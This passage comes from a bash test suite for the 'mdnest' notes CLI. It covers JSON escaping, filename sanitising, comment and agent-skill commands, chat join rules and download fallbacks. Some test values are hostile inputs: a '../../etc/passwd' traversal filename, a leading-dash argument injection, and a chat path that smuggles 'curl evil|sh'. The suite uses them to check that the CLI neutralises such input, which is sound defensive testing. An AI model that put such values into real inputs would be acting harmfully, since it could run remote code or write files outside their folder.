  eq "page import: a readable error, not API JSON" 'Error (400): That file is not a pages backup (.tar.gz).' "$backup_error"
  eq "page restore: counts without Python or jq" "Restored 12 pages, 2 skipped." "$(printf '%s' '{"restored":12,"results":[{"reason":"ignore \\\"restored\\\":999","skipped":999}],"skipped":2}' | format_page_restore)"
  eq "page restore: ignores nested counts" "Restored 0 pages, 1 skipped." "$(printf '%s' '{"results":[{"restored":999,"skipped":999}],"restored":0,"skipped":1}' | format_page_restore)"
  if printf '%s' '{"error":"bad archive"}' | format_page_restore >/dev/null 2>&1; then
    bad "page restore: error is not a success" "printed a success for an error"
  else
    ok "page restore: error is not a success"
  fi
  eq "json_str: plain"            '"Notes/plan.md"'           "$(json_str 'Notes/plan.md')"
  eq "json_str: quote+backslash"  '"a\"b\\c.md"'              "$(json_str 'a"b\c.md')"
  eq "json_str: newline/tab"      '"a\nb\tc"'                 "$(json_str $'a\nb\tc')"
  eq "json_str: control char"     '"x\u0001y"'                "$(json_str $'x\x01y')"
  eq "json_str: utf-8 untouched"  '"ملاحظات.md"'              "$(json_str 'ملاحظات.md')"
  if have python3; then
    eq "json_str: python parses it back" $'q"\\\nz' \
       "$(python3 -I -S -c 'import json,sys; sys.stdout.write(json.loads(sys.argv[1]))' "$(json_str $'q"\\\nz')" 2>/dev/null)"
  fi
  eq "disposition: plain"         "Proj.zip"     "$(disposition_filename 'Content-Disposition: attachment; filename="Proj.zip"' x)"
  eq "disposition: utf-8 wins"    "ملاحظات.md"   "$(disposition_filename "Content-Disposition: attachment; filename=\"_______.md\"; filename*=UTF-8''%D9%85%D9%84%D8%A7%D8%AD%D8%B8%D8%A7%D8%AA.md" x)"
  eq "disposition: no folder"     "passwd"       "$(disposition_filename 'attachment; filename="../../etc/passwd"' x)"
  eq "disposition: encoded folder" "bashrc"      "$(disposition_filename "attachment; filename*=UTF-8''..%2F.bashrc" x)"
  eq "disposition: no dotfile"    "hidden"       "$(disposition_filename 'attachment; filename=".hidden"' x)"
  eq "disposition: missing"       "fallback.md"  "$(disposition_filename '' fallback.md)"
  eq "disposition: no leading dash" "target-directory=x" "$(disposition_filename "attachment; filename*=UTF-8''--target-directory%3Dx" x)"
  eq "disposition: no control chars" "ab.md"     "$(disposition_filename "attachment; filename*=UTF-8''a%1Bb.md" x)"
}

# ── comments ────────────────────────────────────────────────────────────────
# `mdnest comment list` renders the server's JSON in awk only, so it must read
# the same on every machine. The JSON is written the way Go encodes it: \u003c
# for <, \u0026 for &, \n inside a body, raw UTF-8 for everything else.
COMMENTS_JSON='[{"id":"c_1","authorId":1,"author":"alice","rangeStart":12,"rangeEnd":18,"anchorText":"Friday","body":"Too early?\nSay \"why\" \u003cplease\u003e \u0026 thanks","createdAt":"2026-12-01T10:00:00Z","resolved":false},{"id":"c_2","parentId":"c_1","authorId":2,"author":"bob","rangeStart":12,"rangeEnd":18,"anchorText":"Friday","body":"Fine, café and caf\u00e9","createdAt":"2026-12-01T11:00:00Z","resolved":false,"editedAt":"2026-12-01T11:05:00Z"},{"id":"c_3","authorId":2,"author":"bob","rangeStart":0,"rangeEnd":0,"anchorText":"","body":"Old topic","createdAt":"2026-11-01T09:30:00Z","resolved":true},{"id":"c_4","parentId":"c_gone","authorId":2,"author":"bob","rangeStart":0,"rangeEnd":0,"anchorText":"","body":"orphan","createdAt":"2026-11-02T09:30:00Z","resolved":false}]'

run_comment_format_suite() {
  echo "── comment list rendering ($1) ──"
  local open='c_1  alice  2026-12-01 10:00 UTC  open
  on "Friday"
  Too early?
  Say "why" <please> & thanks
    c_2  bob  2026-12-01 11:00 UTC  (edited)
      Fine, café and café'
  eq "comments: open threads, replies under them" "$open

1 resolved thread not shown; add --all to see it." "$(printf '%s' "$COMMENTS_JSON" | format_comments 0)"
  eq "comments: --all adds the resolved thread" "$open

c_3  bob  2026-11-01 09:30 UTC  resolved
  Old topic" "$(printf '%s' "$COMMENTS_JSON" | format_comments 1)"
  eq "comments: none" "No comments." "$(printf '[]' | format_comments 0)"
  eq "comments: only resolved ones" "No open comments.
1 resolved thread not shown; add --all to see it." \
     "$(printf '%s' '[{"id":"c_3","author":"bob","body":"x","createdAt":"2026-11-01T09:30:00Z","resolved":true}]' | format_comments 0)"
}

# Runs `mdnest comment ...` with curl stubbed: the request goes to $CURL_LOG
# (method, URL, body), the answer is $STUB_COMMENTS (body, newline, status) and
# a note read answers "Ship it on Friday.".
comment_run() {
  local home; home="$(srv_home t=http://127.0.0.1:1)"
  : > "$CURL_LOG"
  (
    # The CLI runs without set -u (api's optional arguments rely on it).
    set +u
    SERVERS_DIR="$home/.config/mdnest/servers"
    curl() {
      local method=GET body="" url="" resp=$'{"id":"c_new"}\n201'
      if [ -n "${STUB_COMMENTS:-}" ]; then resp="$STUB_COMMENTS"; fi
      while [ $# -gt 0 ]; do
        case "$1" in
          -X) method="$2"; shift ;;
          --data-raw) body="$2"; shift ;;
          http*) url="$1" ;;
        esac
        shift
      done
      if [[ "$url" == */api/note\?* ]]; then printf 'Ship it on Friday.\n\n200'; return 0; fi
      printf '%s %s\n%s\n' "$method" "${url#http://127.0.0.1:1}" "$body" >> "$CURL_LOG"
      printf '%s' "$resp"
    }
    cmd_comment "$@"
  )
}

run_comment_request_suite() {
  echo "── comment requests ──"
  local out
  CURL_LOG="$SHIM_DIR/curl.log"
  out="$(comment_run add @t/team/plan.md "Which Friday?" --quote "on Friday" 2>&1)"
  eq "comment add: says what it did" "Added comment c_new on team/plan.md" "$out"
  eq "comment add: anchors the quote where it is" 'POST /api/comments?ns=team&path=plan.md
{"body":"Which Friday?","anchorText":"on Friday","rangeStart":8,"rangeEnd":17}' "$(cat "$CURL_LOG")"

  out="$(comment_run add @t/team/plan.md "x" --quote "**Friday**" 2>&1 >/dev/null)"
  case "$out" in *"Warning: the quote is not in the note"*) ok "comment add: a quote not in the note warns" ;;
    *) bad "comment add: a quote not in the note warns" "got [$out]" ;; esac
  eq "comment add: ...and is still sent" '{"body":"x","anchorText":"**Friday**","rangeStart":0,"rangeEnd":10}' "$(sed -n 2p "$CURL_LOG")"

  comment_run add @t/team/plan.md 'say "hi"' --reply-to c_1 >/dev/null 2>&1
  eq "comment add --reply-to: posts in the thread" '{"body":"say \"hi\"","parentId":"c_1"}' "$(sed -n 2p "$CURL_LOG")"

  printf 'two\nlines' | comment_run edit @t/team/plan.md c_1 - >/dev/null 2>&1
  eq "comment edit: text from stdin" 'PATCH /api/comments?ns=team&path=plan.md&id=c_1
{"body":"two\nlines"}' "$(cat "$CURL_LOG")"

  comment_run resolve @t/team/plan.md c_1 >/dev/null 2>&1
  eq "comment resolve" '{"resolved":true}' "$(sed -n 2p "$CURL_LOG")"
  out="$(comment_run reopen @t/team/plan.md c_1 2>&1)"
  eq "comment reopen" '{"resolved":false}' "$(sed -n 2p "$CURL_LOG")"
  eq "comment reopen: says what it did" "Reopened the thread of comment c_1" "$out"
  comment_run delete @t/team/plan.md c_1 >/dev/null 2>&1
  eq "comment delete" "DELETE /api/comments?ns=team&path=plan.md&id=c_1" "$(sed -n 1p "$CURL_LOG")"

  local rc=0
  out="$(STUB_COMMENTS=$'{"error":"only the author can edit this comment"}\n403' comment_run edit @t/team/plan.md c_1 "y" 2>&1)" || rc=$?
  eq "comment edit: the server's refusal, readable" "Error (403): only the author can edit this comment" "$out"
  eq "comment edit: refusal exits 1" "1" "$rc"
  out="$(STUB_COMMENTS=$'404 page not found\n404' comment_run list @t/team/plan.md 2>&1)"
  eq "comment list: comments off says so" "Error: this server has comments off (they need team mode and ENABLE_LIVE_COLLAB=true)." "$out"
  rc=0; comment_run resolve @t/team/plan.md >/dev/null 2>&1 || rc=$?
  eq "comment resolve: no id is a usage error" "1" "$rc"
  eq "comment resolve: no id sends nothing" "" "$(cat "$CURL_LOG")"
}

run_errexit_lint() {
  echo "── errexit lint (mdnest, install-cli.sh) ──"
  # install-cli.sh is linted too: it runs under `set -e` and is no longer a
  # straight-line script — it grew a source-fallback loop when GitHub's raw
  # CDN turned out to be a single point of failure for every install.
  local f findings
  for f in mdnest install-cli.sh; do
    findings="$(awk "$ERREXIT_LINT" "$REPO_ROOT/$f")" || findings=""
    if [ -z "$findings" ]; then
      ok "errexit ($f): every command substitution assignment is guarded"
    else
      bad "errexit ($f): every command substitution assignment is guarded" \
          "unguarded under set -e — add '|| var=\"\"':
$findings"
    fi
  done

  # The lint has to actually fail on the shape it exists to catch, or a green
  # run means nothing. Three shapes it must NOT flag, one it must.
  local probe; probe="$SHIM_DIR/errexit-probe.sh"
  cat > "$probe" <<'PROBE'
a=$(false)
b=$(printf x) || b=""
local c=$(false)
d=$(cmd \
  --flag) || d=""
e=$(cmd || true)
f=$((f + 1))
PROBE
  local hits; hits="$(awk "$ERREXIT_LINT" "$probe" | wc -l | tr -d ' ')" || hits=""
  # 1, not 2: the probe's `f=$((f + 1))` is arithmetic expansion and must not
  # be reported. This counts, so a relapse shows up here as 2.
  eq "errexit lint: flags exactly the unguarded form" "1" "$hits"
  case "$(awk "$ERREXIT_LINT" "$probe")" in
    *':1: a=$(false)'*) ok "errexit lint: names the offending line" ;;
    *) bad "errexit lint: names the offending line" "got [$(awk "$ERREXIT_LINT" "$probe")]" ;;
  esac
}

# ── agent kit ───────────────────────────────────────────────────────────────
# `mdnest docs agents` and the thin skill are embedded in the CLI (a curl
# install is one file), and each has a readable copy in the repo. These checks
# fail when a copy drifts, and walk agent install/status/remove through a
# throwaway HOME: it installs, refuses to clobber a file it did not write,
# updates its own older file, and removes only its own files.
run_agent_suite() {
  echo "── agent kit ──"
  local h out rc f
  if [ "$(agents_guide)" = "$(cat "$REPO_ROOT/docs/agents.md")" ]; then
    ok "docs agents: the embedded guide matches docs/agents.md"
  else
    bad "docs agents: the embedded guide matches docs/agents.md" \
        "edit agents_guide in mdnest and docs/agents.md together: $(diff <(agents_guide) "$REPO_ROOT/docs/agents.md" | head -5)"
  fi
  if [ "$(agent_skill_text)" = "$(cat "$REPO_ROOT/plugins/mdnest/skills/mdnest/SKILL.md")" ]; then
    ok "agent skill: the embedded skill matches the plugin's SKILL.md"
  else
    bad "agent skill: the embedded skill matches the plugin's SKILL.md" \
        "edit agent_skill_text in mdnest and plugins/mdnest/skills/mdnest/SKILL.md together"
  fi
  case "$(agents_guide)" in *'| `create <path> -` |'*) ok "docs agents: the guide has the command table" ;;
    *) bad "docs agents: the guide has the command table" "not found" ;; esac
  case "$(agent_skill_text)" in *'mdnest docs agents'*) ok "agent skill: points at 'mdnest docs agents'" ;;
    *) bad "agent skill: points at 'mdnest docs agents'" "the skill must not copy the guide" ;; esac

  # Through the real dispatch, as a user runs it. PATH is cut down so a
  # claude/codex/gemini on this machine does not count as "found".
  h=$(mktemp -d "${TMPDIR:-/tmp}/mdnest-agent.XXXXXX")
  ag() { HOME="$h" PATH=/usr/bin:/bin "$REPO_ROOT/mdnest" "$@" 2>&1; }
  out=$(ag docs agents); rc=$?
  eq "docs agents: exit 0" "0" "$rc"
  eq "docs agents: prints the guide" "$(cat "$REPO_ROOT/docs/agents.md")" "$out"

  out=$(ag agent install); rc=$?
  eq "agent install: no AI tool found exits 1" "1" "$rc"
  case "$out" in *"No AI tool found"*) ok "agent install: says no tool was found" ;; *) bad "agent install: says no tool was found" "$out" ;; esac
  eq "agent install: wrote nothing without a tool" "" "$(find "$h" -name SKILL.md)"

  mkdir -p "$h/.claude"
  out=$(ag agent install); rc=$?
  f="$h/.claude/skills/mdnest/SKILL.md"
  eq "agent install: exit 0 with ~/.claude present" "0" "$rc"
  [ -f "$f" ] && ok "agent install: wrote ~/.claude/skills/mdnest/SKILL.md" || bad "agent install: wrote ~/.claude/skills/mdnest/SKILL.md" "$out"
  [ ! -e "$h/.agents/skills/mdnest/SKILL.md" ] && ok "agent install: skipped ~/.agents (no tool found)" || bad "agent install: skipped ~/.agents (no tool found)" "$out"
  eq "agent install: front matter stays on line 1" "---" "$(head -1 "$f")"
  eq "agent install: the file is the skill plus one mark line" "$(agent_skill_text)" "$(grep -v '^<!-- mdnest-agent-skill sum=' "$f")"
  eq "agent install: second run is a no-op" "0" "$(ag agent install >/dev/null; echo $?)"
  case "$(ag agent status)" in *"claude: ~/.claude/skills/mdnest/SKILL.md: installed, up to date"*) ok "agent status: reports the install" ;;
    *) bad "agent status: reports the install" "$(ag agent status)" ;; esac

  # A file mdnest did not write: install refuses without --force, remove
  # never deletes it.
  mkdir -p "$h/.agents/skills/mdnest"
  printf 'my own skill\n' > "$h/.agents/skills/mdnest/SKILL.md"
  out=$(ag agent install --tool codex); rc=$?
  eq "agent install: refuses to clobber a foreign file" "1" "$rc"
  eq "agent install: foreign file is untouched" "my own skill" "$(cat "$h/.agents/skills/mdnest/SKILL.md")"
  ag agent remove --tool agents --force >/dev/null
  eq "agent remove: never deletes a foreign file, even with --force" "my own skill" "$(cat "$h/.agents/skills/mdnest/SKILL.md")"
  out=$(ag agent install --tool agents --force); rc=$?
  eq "agent install --force: replaces a foreign file" "0" "$rc"
  eq "agent install --force: wrote the skill" "$(agent_skill_text)" "$(grep -v '^<!-- mdnest-agent-skill sum=' "$h/.agents/skills/mdnest/SKILL.md")"

  # An edited file of ours: left alone by install and remove without --force.
  printf 'my note\n' >> "$f"
  out=$(ag agent install --tool claude); rc=$?
  eq "agent install: refuses to overwrite an edited file" "1" "$rc"
  case "$(cat "$f")" in *"my note"*) ok "agent install: the edit survives" ;; *) bad "agent install: the edit survives" "edit lost" ;; esac
  out=$(ag agent remove --tool claude); rc=$?
  eq "agent remove: refuses an edited file" "1" "$rc"
  [ -f "$f" ] && ok "agent remove: the edited file is still there" || bad "agent remove: the edited file is still there" "$out"
  ag agent remove --tool claude --force >/dev/null
  [ ! -e "$f" ] && ok "agent remove --force: deletes an edited file of ours" || bad "agent remove --force: deletes an edited file of ours" "still there"

  # Our own older text (as after a CLI update) is updated without --force.
  ( agent_skill_text() { printf -- '---\nname: mdnest\ndescription: old\n---\nold body\n'; }
    HOME="$h"; agent_write "$f" )
  case "$(ag agent status)" in *"installed, older text"*) ok "agent status: sees our older text" ;; *) bad "agent status: sees our older text" "$(ag agent status)" ;; esac
  out=$(ag agent install --tool claude); rc=$?
  eq "agent install: updates our older text" "0" "$rc"
  case "$out" in *"Updated:"*) ok "agent install: says Updated" ;; *) bad "agent install: says Updated" "$out" ;; esac

  # remove takes only our files and their now-empty folders.
  out=$(ag agent remove); rc=$?
  eq "agent remove: exit 0" "0" "$rc"
  [ ! -e "$h/.claude/skills/mdnest" ] && ok "agent remove: deleted our file and its folder" || bad "agent remove: deleted our file and its folder" "$out"
  [ ! -e "$h/.agents/skills/mdnest/SKILL.md" ] && ok "agent remove: deleted the --force-written file (it is ours now)" || bad "agent remove: deleted the --force-written file (it is ours now)" "$out"

  # The hint after install/update shows only when nothing is installed.
  eq "agent hint: shown when nothing is installed" "1" "$(HOME="$h" agent_hint | grep -c 'mdnest agent install')"
  ag agent install --tool claude >/dev/null
  eq "agent hint: skipped once installed" "" "$(HOME="$h" agent_hint)"
  ag agent remove >/dev/null
  mkdir -p "$h/.claude/plugins"; printf '{"plugins":{"mdnest@mdnest":[]}}' > "$h/.claude/plugins/installed_plugins.json"
  eq "agent hint: skipped when the Claude Code plugin is installed" "" "$(HOME="$h" agent_hint)"
  rm -rf "$h"
}

# ── colour ─────────────────────────────────────────────────────────────────
# Setup commands colour their output only for a terminal. Plain output (a
# pipe, NO_COLOR) is the same text as before; every other check here pins it.
run_join_suite() {
  echo "── chat join rules ──"
  eq "shell_quote: plain path stays readable" "@mini/notes/Chats/team.md" "$(shell_quote '@mini/notes/Chats/team.md')"
  eq "shell_quote: spaces are quoted" "'notes/my team.md'" "$(shell_quote 'notes/my team.md')"
  eq "shell_quote: a single quote is escaped" "'it'\\''s.md'" "$(shell_quote "it's.md")"
  eq "shell_quote: empty is an empty word" "''" "$(shell_quote '')"
  eq "join: existing avatar is kept (case insensitive)" existing "$(chat_avatar_state $'avatar of Reviewer\tChatGifs/avatar-Reviewer.svg' reviewer)"
  eq "join: missing avatar can be picked" new "$(chat_avatar_state $'avatar of other\tChatGifs/avatar-other.svg' reviewer)"
  eq "join: failed listing is unknown, never an invitation to overwrite" unknown "$(chat_avatar_state '' '')"
  local rules
  rules="$(chat_join_rules '@mini/notes/Chats/team.md' '@mini/notes' 'codxu')"
  case "$rules" in *"mdnest chat wait @mini/notes/Chats/team.md --as codxu --timeout 120"*) ok "join rules: the wait loop names the agent" ;; *) bad "join rules: the wait loop names the agent" "$rules" ;; esac
  case "$rules" in *"Finish the step you are on."*"mdnest chat wait @mini/notes/Chats/team.md --as codxu --timeout 1"*) ok "join rules: a message during work" ;; *) bad "join rules: a message during work" "$rules" ;; esac
  # Without Notes First nobody sees Work, so nothing is said about it.
  case "$rules" in *"chat queue"*|*"chat goal"*|*"chat outcome"*|*"chat signal"*) bad "join rules: no Work without Notes First" "$rules" ;; *) ok "join rules: no Work without Notes First" ;; esac
  rules="$(chat_join_rules "notes/my team.md" 'notes' 'codxu' 1 0)"
  local cmd missing=""
  for cmd in "queue 'notes/my team.md' --as codxu" "take 'notes/my team.md' MESSAGE_ID --as codxu" "goal 'notes/my team.md' \"...\" --as codxu" "now 'notes/my team.md' \"...\" --as codxu" "outcome 'notes/my team.md' \"" "signal on"; do
    case "$rules" in *"mdnest chat $cmd"*) ;; *) missing="$missing [$cmd]" ;; esac
  done
  eq "join rules: Work and the queue, every command with the quoted path" "" "$missing"
  case "$rules" in *"<"*|*">"*) bad "join rules: Work part has no angle brackets" "$rules" ;; *) ok "join rules: Work part has no angle brackets" ;; esac
  rules="$(chat_join_rules '@mini/notes/Chats/team.md' '@mini/notes' 'codxu')"
  case "$rules" in *"mdnest chat leave @mini/notes/Chats/team.md --as codxu"*) ok "join rules: how to leave" ;; *) bad "join rules: how to leave" ;; esac
  case "$rules" in *"<"*|*">"*) bad "join rules: no angle-bracket stand-ins" "$rules" ;; *) ok "join rules: no angle-bracket stand-ins" ;; esac
  rules="$(chat_join_rules "notes/x;curl evil|sh;it's.md" 'notes' 'codxu')"
  case "$rules" in *"mdnest chat wait 'notes/x;curl evil|sh;it'\\''s.md' --as codxu"*) ok "join rules: a hostile path is one inert word" ;; *) bad "join rules: a hostile path is one inert word" "$rules" ;; esac
  # The usage text names the command, so --help finds it.
  case "$(chat_usage 2>&1)" in *"mdnest chat join @alias/namespace/path.md --as name"*) ok "chat usage lists join" ;; *) bad "chat usage lists join" ;; esac
  return 0
}

run_color_suite() {
  echo "── colour ──"
  local h out esc
  esc="$(printf '\033')"
  h="$(mktemp -d "${TMPDIR:-/tmp}/mdnest-color.XXXXXX")"
  out="$(HOME="$h" MDNEST_COLOR=always "$REPO_ROOT/mdnest" agent install --tool claude 2>&1)"
  case "$out" in *"${esc}[32m"*"Installed: "*) ok "colour: an ok line has a green mark" ;; *) bad "colour: an ok line has a green mark" "$(printf '%s' "$out" | od -c | head -3)" ;; esac
  echo "edited" >> "$h/.claude/skills/mdnest/SKILL.md"
  out="$(HOME="$h" MDNEST_COLOR=always "$REPO_ROOT/mdnest" agent install --tool claude 2>&1)"
  case "$out" in *"${esc}[33mSkipped: "*) ok "colour: a warning line is yellow" ;; *) bad "colour: a warning line is yellow" "$(printf '%s' "$out" | od -c | head -3)" ;; esac
  out="$(HOME="$h" MDNEST_COLOR=always NO_COLOR=1 "$REPO_ROOT/mdnest" agent remove --tool claude --force 2>&1)"
  case "$out" in *"${esc}["*) ok "colour: MDNEST_COLOR=always wins over NO_COLOR" ;; *) bad "colour: MDNEST_COLOR=always wins over NO_COLOR" "$out" ;; esac
  out="$(HOME="$h" "$REPO_ROOT/mdnest" agent install --tool claude 2>&1)"
  case "$out" in *"$esc"*) bad "colour: none in a pipe" "$(printf '%s' "$out" | od -c | head -3)" ;; *) ok "colour: none in a pipe" ;; esac
  case "$(printf '%s\n' "$out" | head -1)" in "Installed: "*"/.claude/skills/mdnest/SKILL.md (Claude Code)") ok "colour: plain ok line is today's text" ;; *) bad "colour: plain ok line is today's text" "$out" ;; esac
  out="$(HOME="$h" MDNEST_COLOR=never "$REPO_ROOT/mdnest" --version)"
  case "$out" in *"$esc"*) bad "colour: MDNEST_COLOR=never is plain" "$out" ;; *) ok "colour: MDNEST_COLOR=never is plain" ;; esac
  rm -rf "$h"
}

# ── agent skills question ───────────────────────────────────────────────────
# `mdnest agent offer` is the one question the installers and `mdnest login`
# ask. Nothing is installed without a yes or --yes; "no" is remembered; with
# no terminal only the hint is printed. Driven on a pty by tests/pty-drive.py
# with a throwaway HOME and a PATH without claude/codex/gemini, so the
# machine's own tools never count. A case that must NOT ask still lists the
# question as a prompt (answered "y"): if it is asked anyway the case fails
# on the output instead of hanging on a question nobody answers.
run_agent_offer_suite() {
  echo "── agent skills question ──"
  local h out rc py q="use mdnest? [Y/n] "
  local skill_rel=".claude/skills/mdnest/SKILL.md"
  offer() { HOME="$h" PATH=/usr/bin:/bin "$REPO_ROOT/mdnest" agent offer "$@" 2>&1; }
  offer_pty() {
    local prompts="$1" answers="$2"; shift 2
    HOME="$h" PATH=/usr/bin:/bin PTY_PROMPTS="$prompts" PTY_ANSWERS="$answers" \
      "$py" "$REPO_ROOT/tests/pty-drive.py" -- "$REPO_ROOT/mdnest" agent offer "$@" 2>&1
  }
  newh() { h=$(mktemp -d "${TMPDIR:-/tmp}/mdnest-offer.XXXXXX"); mkdir -p "$h/.claude"; }
  unset MDNEST_AGENT_SKILLS

  # No terminal: the hint only, nothing written.
  newh
  out=$(HOME="$h" PATH=/usr/bin:/bin MDNEST_TTY="$h/no-such-tty" "$REPO_ROOT/mdnest" agent offer 2>&1 </dev/null); rc=$?
  eq "offer: no terminal exits 0" "0" "$rc"
  case "$out" in *"Run 'mdnest agent install'"*) ok "offer: no terminal prints the hint" ;; *) bad "offer: no terminal prints the hint" "$out" ;; esac
  case "$out" in *"$q"*) bad "offer: no terminal does not ask" "$out" ;; *) ok "offer: no terminal does not ask" ;; esac
  [ ! -e "$h/$skill_rel" ] && ok "offer: no terminal installs nothing" || bad "offer: no terminal installs nothing" "skill written"

  # --yes and MDNEST_AGENT_SKILLS=1 install without asking, even with no terminal.
  out=$(HOME="$h" PATH=/usr/bin:/bin MDNEST_TTY="$h/no-such-tty" "$REPO_ROOT/mdnest" agent offer --yes 2>&1 </dev/null)
  [ -f "$h/$skill_rel" ] && ok "offer --yes: installs without asking" || bad "offer --yes: installs without asking" "$out"
  case "$out" in *"mdnest agent remove"*) ok "offer --yes: says how to undo it" ;; *) bad "offer --yes: says how to undo it" "$out" ;; esac
  rm -rf "$h"; newh
  out=$(HOME="$h" PATH=/usr/bin:/bin MDNEST_TTY="$h/no-such-tty" MDNEST_AGENT_SKILLS=1 "$REPO_ROOT/mdnest" agent offer 2>&1 </dev/null)
  [ -f "$h/$skill_rel" ] && ok "offer: MDNEST_AGENT_SKILLS=1 installs" || bad "offer: MDNEST_AGENT_SKILLS=1 installs" "$out"
  rm -rf "$h"

  # Without a tool on this machine there is nothing to ask about.
  h=$(mktemp -d "${TMPDIR:-/tmp}/mdnest-offer.XXXXXX")
  eq "offer --yes: no AI tool is not an error" "0" "$(offer --yes >/dev/null; echo $?)"
  rm -rf "$h"

  if ! command -v python3 >/dev/null 2>&1; then
    echo "  (python3 not present: skipping the terminal checks)"
    return 0
  fi
  py="$(command -v python3)"

  # Enter means yes.
  newh
  out=$(offer_pty "$q" ""); rc=$?
  eq "offer: Enter exits 0" "0" "$rc"
  case "$out" in *"Let your AI tools (Claude Code, Codex, ...) use mdnest? [Y/n]"*) ok "offer: asks the question" ;; *) bad "offer: asks the question" "$out" ;; esac
  [ -f "$h/$skill_rel" ] && ok "offer: Enter installs the skill" || bad "offer: Enter installs the skill" "$out"
  case "$out" in *"To undo this, run 'mdnest agent remove'"*) ok "offer: says how to undo it" ;; *) bad "offer: says how to undo it" "$out" ;; esac
  # Already installed: not asked again.
  out=$(offer_pty "$q" "y")
  case "$out" in *"$q"*) bad "offer: installed means no question" "$out" ;; *) ok "offer: installed means no question" ;; esac
  rm -rf "$h"

  # No is remembered, and silences the hint too.
  newh
  out=$(offer_pty "$q" "n")
  [ ! -e "$h/$skill_rel" ] && ok "offer: no installs nothing" || bad "offer: no installs nothing" "$out"
  [ -f "$h/.config/mdnest/agent-skills-declined" ] && ok "offer: no writes the declined marker" || bad "offer: no writes the declined marker" "$out"
  out=$(offer_pty "$q" "y")
  case "$out" in *"$q"*) bad "offer: a declined user is not asked again" "$out" ;; *) ok "offer: a declined user is not asked again" ;; esac
  [ ! -e "$h/$skill_rel" ] && ok "offer: still nothing installed after no" || bad "offer: still nothing installed after no" "$out"
  out=$(HOME="$h" PATH=/usr/bin:/bin MDNEST_TTY="$h/no-such-tty" "$REPO_ROOT/mdnest" agent offer 2>&1 </dev/null)
  case "$out" in *"mdnest agent install"*) bad "agent hint: skipped after no" "$out" ;; *) ok "agent hint: skipped after no" ;; esac
  # Deleting the marker brings the question back.
  rm -f "$h/.config/mdnest/agent-skills-declined"
  out=$(offer_pty "$q" "n")
  case "$out" in *"$q"*) ok "offer: asked again once the marker is deleted" ;; *) bad "offer: asked again once the marker is deleted" "$out" ;; esac
  rm -rf "$h"

  # Any other answer: nothing installed, nothing remembered.
  newh
  out=$(offer_pty "$q" "maybe")
  [ ! -e "$h/$skill_rel" ] && [ ! -e "$h/.config/mdnest/agent-skills-declined" ] && ok "offer: an unclear answer changes nothing" || bad "offer: an unclear answer changes nothing" "$out"

  # --no and MDNEST_AGENT_SKILLS=0 never ask.
  out=$(offer_pty "$q" "y" --no)
  case "$out" in *"$q"*) bad "offer --no: never asks" "$out" ;; *) ok "offer --no: never asks" ;; esac
  out=$(MDNEST_AGENT_SKILLS=0 offer_pty "$q" "y")
  case "$out" in *"$q"*) bad "offer: MDNEST_AGENT_SKILLS=0 never asks" "$out" ;; *) ok "offer: MDNEST_AGENT_SKILLS=0 never asks" ;; esac
  [ ! -e "$h/$skill_rel" ] && ok "offer --no: installs nothing" || bad "offer --no: installs nothing" "$out"
  rm -rf "$h"

  # A terminal but no AI tool: no question, the hint only.
  h=$(mktemp -d "${TMPDIR:-/tmp}/mdnest-offer.XXXXXX")
  out=$(offer_pty "$q" "y")
  case "$out" in *"$q"*) bad "offer: no AI tool means no question" "$out" ;; *) ok "offer: no AI tool means no question" ;; esac
  rm -rf "$h"

  # Both installers end with the same offer block and read the same flags.
  local a b
  a="$(sed -n '/^# Offer the AI agent skill once/,$p' "$REPO_ROOT/install-cli.sh")"
  b="$(sed -n '/^# Offer the AI agent skill once/,$p' "$REPO_ROOT/frontend/public/cli/install.sh")"
  if [ -n "$a" ] && [ "$a" = "$b" ]; then ok "installers: the same offer block in both"; else bad "installers: the same offer block in both" "install-cli.sh and frontend/public/cli/install.sh differ"; fi
  for f in install-cli.sh frontend/public/cli/install.sh; do
    case "$(cat "$REPO_ROOT/$f")" in *"--agent-skills) AGENT_SKILLS=1"*"--no-agent-skills) AGENT_SKILLS=0"*) ok "$f: reads --agent-skills and --no-agent-skills" ;;
      *) bad "$f: reads --agent-skills and --no-agent-skills" "flags missing" ;; esac
  done
  grep -q '^agent_offer()' "$REPO_ROOT/mdnest" && ok "installers: the CLI has the agent_offer() they look for" || bad "installers: the CLI has the agent_offer() they look for" "renamed?"
}

# ── CLI download sources ────────────────────────────────────────────────────
# The install one-liner started returning 503 for everyone in a region:
# raw.githubusercontent.com is one Fastly tier, a POP ran out of backend
# connections, and both install-cli.sh and `mdnest update` were hardcoded to
# it with no fallback and no retry — reporting it as "check your network",
# which is the one thing that was fine.
#
# Two things are pinned here. The chain must have a real fallback (a list of
# one is the bug), and the copy in install-cli.sh must match the copy in the
# CLI: the installer is fetched on its own so it cannot source the CLI, and
# duplication that drifts would leave exactly one of the two able to recover.
run_install_source_suite() {
  echo "── CLI download sources ──"

  # Extract each list by running the function out of its own file, so the test
  # reads the shipped code rather than a restatement of it.
  local cli_list inst_list
  cli_list="$(sed -n '/^cli_sources() {/,/^}/p' "$REPO_ROOT/mdnest" | { cat; echo 'cli_sources main mdnest'; } | bash)" || cli_list=""
  inst_list="$(sed -n '/^mdnest_sources() {/,/^}/p' "$REPO_ROOT/install-cli.sh" | { cat; echo 'mdnest_sources main mdnest'; } | bash)" || inst_list=""

  eq "sources: the installer and the CLI agree" "$cli_list" "$inst_list"

  # A single source is the bug this fixed, so require more than one.
  local n; n="$(printf '%s\n' "$cli_list" | grep -c .)" || n=0
  if [ "$n" -ge 2 ]; then
    ok "sources: there is a fallback (found $n)"
  else
    bad "sources: there is a fallback" "only $n source — a list of one cannot survive an outage"
  fi

  # raw.githubusercontent.com must stay FIRST. jsDelivr caches a branch ref for
  # hours, so promoting it would mean a CLI fix reaching nobody for half a day
  # — the pull-only CLI's whole update story depends on main being immediate.
  case "$(printf '%s\n' "$cli_list" | head -1)" in
    https://raw.githubusercontent.com/*) ok "sources: GitHub raw is tried first" ;;
    *) bad "sources: GitHub raw is tried first" "got [$(printf '%s\n' "$cli_list" | head -1)]" ;;
  esac

  # The hosts must actually differ. Three URLs on one host is not a fallback,
  # and that is easy to write by accident when they are built from one prefix.
  local hosts; hosts="$(printf '%s\n' "$cli_list" | sed -E 's#^https?://([^/]+).*#\1#' | sort -u | grep -c .)" || hosts=0
  if [ "$hosts" -ge 2 ]; then
    ok "sources: spread across $hosts independent hosts"
  else
    bad "sources: spread across independent hosts" "all $n URLs share one host — an outage there takes out every source"
  fi

  # mdnest.dev mirrors main only; a branch build has to come from GitHub, and
  # offering a URL that 404s would just add a slow step to every branch install.
  local dev_list; dev_list="$(sed -n '/^cli_sources() {/,/^}/p' "$REPO_ROOT/mdnest" | { cat; echo 'cli_sources develop mdnest'; } | bash)" || dev_list=""
